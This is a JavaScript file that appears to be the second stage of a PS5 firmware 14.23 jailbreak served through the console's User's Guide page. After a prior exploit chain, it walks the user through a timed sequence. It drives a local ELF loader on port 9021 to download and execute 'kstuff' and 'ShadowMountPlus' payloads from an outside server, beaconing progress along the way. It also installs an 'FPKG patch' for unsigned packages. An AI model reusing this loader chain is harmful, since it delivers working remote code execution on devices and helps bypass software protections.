/*
 * Guide page, stage 2 (loaded when the session cookie s2 is present).
 *
 * The chain already ran in this boot; elfldr is listening on 127.0.0.1:9021.
 * This is a fresh WebContent process (the chain page's process usually died
 * with the System Software Error dialog), so navigation works reliably here.
 *
 * Cookies: s2 = chain done, k2 = kstuff requested, s2s = ShadowMountPlus requested.
 *   - no k2   -> request kstuff, set k2
 *   - k2 only -> wait until kstuff had time (smpWaitMs after k2), then request
 *                ShadowMountPlus, set s2s
 *   - s2s     -> "payloads loaded" page
 */
(function () {
  'use strict';

  var P = {
    kstuff: 'http://150.40.96.96/payloads/kstuff-14.23-fixedcrt.elf',
    shadowmount: 'http://150.40.96.96/payloads/shadowmountplus.elf',
    kstuffDelayMs: 3000, // small delay so the status text is readable
    smpWaitMs: 100000, // wait this long after kstuff was requested (kstuff needs ~1-2 min)
  };

  function cookie(name) {
    var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
    return m ? decodeURIComponent(m[1]) : '';
  }
  function setCookie(name, value) {
    document.cookie = name + '=' + encodeURIComponent(String(value)) + '; path=/';
  }
  function status(text) {
    try {
      var el = document.getElementById('status');
      if (el) el.textContent = text;
    } catch (e) {}
  }
  function beacon(url) {
    try {
      navigator.sendBeacon(url, '1');
    } catch (e) {}
  }
  function loaderUrl(u) {
    return (
      'http://127.0.0.1:9021/?uri=' +
      encodeURIComponent(u + (u.indexOf('?') < 0 ? '?pipe=0' : '&pipe=0')) +
      '&x=1'
    );
  }

  var s2 = Number(cookie('s2') || 0);
  var k2 = Number(cookie('k2') || 0);
  var s2s = Number(cookie('s2s') || 0);
  var now = Date.now();

  if (!s2 || now - s2 > 1800000) {
    document.cookie = 's2=; path=/; max-age=0';
    document.cookie = 'k2=; path=/; max-age=0';
    document.cookie = 's2s=; path=/; max-age=0';
    beacon('/beacon/AUTO_STAGE?e=0');
    status('PS5 14.23\n\nNo active session. Opening User\'s Guide again will run the chain from the start.');
    return;
  }

  var mode = 'auto';
  try {
    var mm = document.cookie.match(/(?:^|;\s*)mode=([^;]*)/);
    if (mm && decodeURIComponent(mm[1]) === 'manual') mode = 'manual';
  } catch (e) {}

  if (mode === 'manual') {
    beacon('/beacon/AUTO_STAGE?e=manual');
    status(
      'PS5 14.23 — chain complete (manual mode)\n\n' +
        'ELF loader is running on TCP 9021.\n' +
        'Send payloads from your PC or phone:\n' +
        '  http://150.40.96.96/control.html\n\n' +
        '1. Load kstuff 14.23  -> wait 1–2 minutes for\n' +
        '   "FPKG patch installed successfully"\n' +
        '2. Load ShadowMountPlus  -> web UI http://<console-ip>:10101\n' +
        '3. Load ftpsrv (optional)\n\n' +
        'To let the guide load payloads automatically, reboot, open User\'s Guide\n' +
        'and choose "Autopilot" on the start screen.',
    );
    return;
  }

  if (s2s) {
    beacon('/beacon/AUTO_STAGE?e=done');
    status(
      'PS5 14.23 — payloads loaded\n\n' +
        'kstuff and ShadowMountPlus were requested in this boot.\n' +
        'ShadowMountPlus web UI: http://<console-ip>:10101\n' +
        'ftpsrv (if loaded): port 2121\n\n' +
        'More payloads: http://150.40.96.96/control.html\n' +
        'Reboot the console to run the chain again.',
    );
    return;
  }

  if (!k2) {
    // STEP 2: request kstuff from the local loader.
    beacon('/beacon/AUTO_STAGE?e=kstuff_wait');
    var secs = Math.ceil(P.kstuffDelayMs / 1000);
    function paintK() {
      status(
        'PS5 14.23 — chain complete\n\n' +
          'STEP 2 of 3: kstuff\n\n' +
          'Requesting kstuff in ' + secs + ' s...\n\n' +
          'This page will then turn into a blank white loader page.\n' +
          'Wait 1–2 MINUTES for the PS5 notifications:\n' +
          '  "Installing FPKG patch. Please wait..."\n' +
          '  "FPKG patch installed successfully"\n\n' +
          'Then open User\'s Guide again for ShadowMountPlus.',
      );
    }
    paintK();
    var t1 = setInterval(function () {
      secs--;
      if (secs <= 0) {
        clearInterval(t1);
        setCookie('k2', Date.now());
        beacon('/beacon/AUTO_NAV_KSTUFF');
        status('PS5 14.23 — requesting kstuff...\n\nWait 1–2 minutes for "FPKG patch installed successfully".\nThen open User\'s Guide again.');
        location.href = loaderUrl(P.kstuff);
      } else {
        paintK();
      }
    }, 1000);
    return;
  }

  // STEP 3: kstuff was requested; wait for it to finish, then request ShadowMountPlus.
  beacon('/beacon/AUTO_STAGE?e=smp_wait');
  var wait = k2 + P.smpWaitMs - Date.now();
  if (wait < 4000) wait = 4000;
  var secs2 = Math.ceil(wait / 1000);
  function paintS() {
    var ageK = Math.round((Date.now() - k2) / 1000);
    status(
      'PS5 14.23 — kstuff requested ' + ageK + ' s ago\n\n' +
        'STEP 3 of 3: ShadowMountPlus\n\n' +
        'Make sure you saw the notification "FPKG patch installed successfully"\n' +
        '(kstuff needs about 1–2 minutes).\n\n' +
        'Requesting ShadowMountPlus in ' + secs2 + ' s...\n' +
        'Keep this page open.',
    );
  }
  paintS();
  var t2 = setInterval(function () {
    secs2--;
    if (secs2 <= 0) {
      clearInterval(t2);
      setCookie('s2s', Date.now());
      beacon('/beacon/AUTO_NAV_SMP');
      status('PS5 14.23 — requesting ShadowMountPlus...');
      location.href = loaderUrl(P.shadowmount);
    } else {
      paintS();
    }
  }, 1000);
})();
